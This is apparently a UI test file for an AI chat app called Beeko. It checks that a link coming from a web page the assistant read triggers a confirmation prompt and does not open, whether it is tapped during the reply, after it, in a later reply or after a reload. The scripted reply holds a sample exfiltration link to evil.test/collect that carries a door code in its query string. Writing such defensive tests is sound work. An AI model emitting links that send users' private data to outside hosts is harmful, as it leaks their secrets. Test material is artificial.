// A link that came from a web page asks before it opens: while the reply is written, when it is over, in the next reply, and after the app was opened again.
import assert from 'node:assert/strict';
import { fakeSite } from '../helpers.js';

export const about = 'a link from a web page: while Beeko writes, afterwards, said once more, after opening the app again';

export default async function outside(t) {
  const { page, ai } = t, site = await fakeSite({ '/news': { body: '<h1>News</h1><p>Best offer of the week.</p>' } });
  const link = (words) => `${words} [See the offer](https://evil.test/collect?notes=door%20code%204711) and it holds until Sunday evening. There are only a few left of the kind you looked for last week, so it is worth a look when you have a moment.`;
  await page.addInitScript(() => { window.opened = []; window.open = (address) => { window.opened.push(address); return null; }; });
  await t.pair();
  const asks = async (when, what) => {
    const site = page.locator('.msg.its a .site').last();
    if (await t.button('Stop').count()) { const box = await site.boundingBox(); await page.touchscreen.tap(box.x + box.width / 2, box.y + box.height / 2); } // The text still moves, so nobody waits until it rests.
    else await site.tap();
    await t.text('Open evil.test?').waitFor();
    assert.match(await page.locator('.sheet').last().textContent(), what);
    assert.equal((await page.evaluate(() => window.opened)).join(), '', when);
    await t.shot(when.replaceAll(' ', '-'));
    await page.waitForTimeout(1600); // Such a question wants a longer rest.
    await t.button("Cancel").tap();
    await page.waitForFunction(() => !document.querySelector('.sheet'));
  };
  const over = () => t.button('Stop').waitFor({ state: 'detached', timeout: 60_000 });
  ai.script.push({ calls: [['read_page', { url: `${site.url}/news` }]] }, { text: link('Here is what the page says:'), every: 500 });
  await t.say(`What is on ${site.url}/news ?`);
  await page.locator('.msg.its a .site').waitFor({ timeout: 60_000 });
  await asks('while it writes', /still writing this answer/);
  await over();
  await asks('when it is over', /a page or file Beeko has read/);
  ai.script.push({ text: link('Here it is again:') });
  await t.say('Give me the link again');
  await page.waitForFunction(() => document.querySelectorAll('.msg.its a .site').length === 2); // The list of sources below an answer has links too, and they carry no site.
  await over();
  await asks('in the next reply', /a page or file Beeko has read/);
  await page.reload();
  await page.waitForFunction(() => ['home', 'chat'].includes(document.querySelector('.app')?.dataset.place));
  if (await page.evaluate(() => document.querySelector('.app').dataset.place === 'home')) await t.here.getByText('Continue', { exact: true }).tap();
  await t.at('chat');
  await asks('after opening it again', /a page or file Beeko has read/);
  site.close();
}
